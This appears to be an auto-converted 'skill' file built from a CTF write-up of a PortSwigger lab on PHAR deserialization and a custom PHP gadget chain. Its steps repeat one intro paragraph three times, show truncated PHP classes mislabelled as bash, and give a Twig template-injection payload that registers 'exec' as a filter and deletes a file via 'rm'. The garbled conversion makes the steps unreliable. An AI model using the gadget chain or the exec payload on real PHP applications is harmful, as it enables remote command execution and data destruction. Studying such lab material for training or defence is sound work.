---
id: challenge-using-phar-deserialization-to-deploy-a-custom-gadget-chain-1074ae
name: Using PHAR deserialization to deploy a custom gadget chain
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Using PHAR deserialization to deploy a custom gadget chain! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆
category: web
triggers: [using phar deserialization to deploy a custom gadget chain, deserialization, unknown, phar, deploy, custom, gadget, chain]
tools: [burpsuite, file, git]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-7b7013b20ef5
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Using PHAR deserialization to deploy a custom gadget chain

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-7b7013b20ef5.json` (`TECH-B97180CB27C9EF83`)
**Source validation:** `imported`

## When to use

- Using PHAR deserialization to deploy a custom gadget chain
- deserialization
- Unknown

## Steps

### 1. Exploitation

Login as user wiener: In here, we can upload an avatar image file. We can try to upload a valid image file: Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /my-account/avatar. Let's view our avatar: It reaches /cgi-bin/avatar.php, with GET parameter avatar and it's value is our username. Let's check /cgi-bin: As you can see, it has 3 PHP files: CustomTemplate.php, Blog.php, avatar.php. The first two of them's source code can be view, as it appended a ~

```bash
template_file_path = $template_file_path;
    }

    private function isTemplateLocked() {
        return file_exists($this->lockFilePath());
    }

    public function getTemplate() {
        return file_get_contents($this->template_file_path);
    }

    public function saveTemplate($template) {
        if (!isTemplateLocked()) {
            if (file_put_contents($this->lockFilePath(), "") === false) {
                throw new Exception("Could not write to " . $this->lockFilePath());
            }
            if (file_put_contents($this->template_file_path, $template) === false) {
                throw new Exception("Could not write to " . $this->template_file_path);
            }
        }
    }

    function __destruct() {
        // Carlos thought this would be a good idea
        @unlink($this->lockFilePath());
    }

    private function lockFilePath()
    {
        return 'templates/' . $this->template_file_path . '.lock';
    }
}

?>
```

**Expected:** {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}

### 2. Exploitation (command 2)

Login as user wiener: In here, we can upload an avatar image file. We can try to upload a valid image file: Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /my-account/avatar. Let's view our avatar: It reaches /cgi-bin/avatar.php, with GET parameter avatar and it's value is our username. Let's check /cgi-bin: As you can see, it has 3 PHP files: CustomTemplate.php, Blog.php, avatar.php. The first two of them's source code can be view, as it appended a ~

```bash
user = $user;
        $this->desc = $desc;
    }

    public function __toString() {
        return $this->twig->render('index', ['user' => $this->user]);
    }

    public function __wakeup() {
        $loader = new Twig_Loader_Array([
            'index' => $this->desc,
        ]);
        $this->twig = new Twig_Environment($loader);
    }

    public function __sleep() {
        return ["user", "desc"];
    }
}

?>
```

**Expected:** {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}

### 3. Exploitation (command 3)

Login as user wiener: In here, we can upload an avatar image file. We can try to upload a valid image file: Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /my-account/avatar. Let's view our avatar: It reaches /cgi-bin/avatar.php, with GET parameter avatar and it's value is our username. Let's check /cgi-bin: As you can see, it has 3 PHP files: CustomTemplate.php, Blog.php, avatar.php. The first two of them's source code can be view, as it appended a ~

```bash
class CustomTemplate {}
class Blog {}

$object = new CustomTemplate;
$blog = new Blog;

$blog->user = 'any_user_you_want';
$blog->desc = '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}';

$object->template_file_path = $blog;
```

**Expected:** {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
